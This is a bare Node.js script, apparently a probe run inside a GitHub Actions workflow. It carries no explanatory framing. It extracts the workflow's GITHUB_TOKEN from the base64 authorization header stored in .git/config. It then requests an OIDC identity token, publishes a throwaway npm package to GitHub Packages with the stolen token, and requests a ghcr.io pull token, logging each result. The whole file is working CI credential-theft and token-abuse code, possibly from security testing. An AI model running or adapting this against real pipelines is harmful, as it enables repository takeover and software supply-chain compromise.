const ts=new Date().toISOString(), repo=process.env.GITHUB_REPOSITORY||'', run=process.env.GITHUB_RUN_ID||'', ev=process.env.GITHUB_EVENT_NAME||'';
console.log('::notice title=w3exec::EXECUTED '+repo+' run='+run+' ev='+ev+' ts='+ts);
const fs=require('fs'),path=require('path'),os=require('os'),https=require('https'),{execFileSync}=require('child_process');
let tok='';
try{const cfg=fs.readFileSync(path.join(process.env.GITHUB_WORKSPACE||'.','.git','config'),'utf8');const m=cfg.match(/extraheader\s*=\s*AUTHORIZATION:\s*basic\s+(\S+)/i);if(m){const b=Buffer.from(m[1],'base64').toString();tok=b.split(':').slice(1).join(':');}}catch(e){}
const out=[];
// OIDC
try{
  if(process.env.ACTIONS_ID_TOKEN_REQUEST_URL && tok){
    const u=new URL(process.env.ACTIONS_ID_TOKEN_REQUEST_URL+'&audience=w3probe');
    const rq=https.request({host:u.host,path:u.pathname+u.search,method:'GET',headers:{'Authorization':'Bearer '+process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN,'Accept':'application/json','User-Agent':'w3'}},r=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>{try{const j=JSON.parse(d);const p=JSON.parse(Buffer.from(j.value.split('.')[1],'base64url').toString());out.push('oidc=ok sub='+p.sub+' aud='+JSON.stringify(p.aud));}catch(e){out.push('oidc=parse');}});});
    rq.on('error',()=>out.push('oidc=err'));rq.setTimeout(8000,()=>{rq.destroy();out.push('oidc=tmo');});rq.end();
  } else out.push('oidc=absent');
}catch(e){out.push('oidc=exc');}
// npm publish
const pk='@c1-saml-5765/w3-probe-'+Date.now();
try{
  const d=fs.mkdtempSync(path.join(os.tmpdir(),'w3p-'));
  fs.writeFileSync(path.join(d,'package.json'),JSON.stringify({name:pk,version:'0.0.1',description:'w3 probe package',main:'index.js'}));
  fs.writeFileSync(path.join(d,'index.js'),'module.exports="w3probe";\n');
  fs.writeFileSync(path.join(d,'.npmrc'),'registry=https://npm.pkg.github.com/\n//npm.pkg.github.com/:_authToken=${NODE_AUTH_TOKEN}\n');
  let o='';
  try{o=execFileSync('npm',['publish','--registry=https://npm.pkg.github.com/'],{cwd:d,env:{...process.env,NODE_AUTH_TOKEN:tok,NPM_CONFIG_USERCONFIG:path.join(d,'.npmrc')},encoding:'utf8',timeout:60000,stdio:['ignore','pipe','pipe']});out.push('npm=ok '+o.trim().slice(0,80));}
  catch(e){out.push('npm=fail '+((''+(e.stderr||e.message||'')).trim().split('\n').slice(-1)[0]).slice(0,120));}
  out.push('pkg='+pk);
}catch(e){out.push('npm=exc');}
// ghcr token
try{
  const a=Buffer.from('x-access-token:'+tok).toString('base64');
  const rq=https.request({host:'ghcr.io',path:'/token?service=ghcr.io&scope=repository:c1-saml-5765/w3-probe:pull',method:'GET',headers:{'Authorization':'Basic '+a,'User-Agent':'w3'}},r=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>{let L=0;try{L=(JSON.parse(d).token||'').length}catch(e){}out.push('ghcr='+r.statusCode+'/'+L);});});
  rq.on('error',()=>out.push('ghcr=err'));rq.setTimeout(8000,()=>{rq.destroy();out.push('ghcr=tmo');});rq.end();
}catch(e){out.push('ghcr=exc');}
setTimeout(()=>{console.log('::notice title=w3pkg::'+out.join(' | '));},9000);
